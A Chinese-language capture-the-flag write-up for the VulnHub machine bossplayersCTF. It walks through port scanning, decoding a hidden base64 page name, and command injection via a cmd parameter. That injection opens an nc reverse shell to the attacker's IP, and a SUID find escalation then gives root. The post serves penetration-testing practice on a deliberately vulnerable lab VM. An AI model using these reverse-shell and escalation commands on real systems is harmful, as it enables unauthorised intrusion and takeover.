---
date: 2023-08-01T08:23:49+08:00
title : 'VulnHub-bossplayersCTF'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.94 scan initiated Mon Jul 31 20:06:21 2023 as: nmap -sT -sC -sV -O -A -p22,80 -o nmap_details.txt 192.168.56.113
mass_dns: warning: Unable to determine any DNS servers. Reverse DNS is disabled. Try using --system-dns or specify valid servers with --dns-servers
Nmap scan report for 192.168.56.113
Host is up (0.00058s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10 (protocol 2.0)
| ssh-hostkey:
|   2048 ac:0d:1e:71:40:ef:6e:65:91:95:8d:1c:13:13:8e:3e (RSA)
|   256 24:9e:27:18:df:a4:78:3b:0d:11:8a:92:72:bd:05:8d (ECDSA)
|_  256 26:32:8d:73:89:05:29:43:8e:a1:13:ba:4f:83:53:f8 (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.38 (Debian)
MAC Address: 08:00:27:D4:C8:CC (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.9
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ gobuster dir -u http://192.168.56.113/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt,php
/index.html           (Status: 200) [Size: 575]
/robots.txt           (Status: 200) [Size: 53]
/logs.php             (Status: 200) [Size: 34093]

$ curl -i -L http://192.168.56.113
```

获得注释信息：

```text
 <!--WkRJNWVXRXliSFZhTW14MVkwaEtkbG96U214ak0wMTFZMGRvZDBOblBUMEsK-->

$ echo 'WkRJNWVXRXliSFZhTW14MVkwaEtkbG96U214ak0wMTFZMGRvZDBOblBUMEsK' |base64 -d|base64 -d |base64 -d
workinginprogress.php


$ curl -i -L http://192.168.56.113/workinginprogress.php

<h3>System Install:</h3>
<p>Linux Debian - [*]</p>
<p>APACHE2 - [*]</p>
<p>PHP - [*]</p>

<h3>Outstanding:</h3>
<p>Test ping command - [ ]</p>
<p>Fix Privilege Escalation - [ ]</p>

<h3>Completed:</h3>
<p>Say Hi to Haley - [*]</p>
```

获得信息，可以执行命令

尝试在浏览器中访问http://192.168.56.113/workinginprogress.php?cmd=ls

获得底部回显index.html logs.php robots.txt workinginprogress.php

浏览器中访问http://192.168.56.113/workinginprogress.php?cmd=nc 192.168.56.102 4444 -e /bin/bash

本地nc -lvnp 4444监听

成功获得shell

```text
www-data@bossplayers:/var/www/html$ find . -exec /bin/bash -p \;

bash-5.0# id
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root) groups=0(root),33(www-data)

bash-5.0# cat root.txt
Y29uZ3JhdHVsYXRpb25zCg==
```
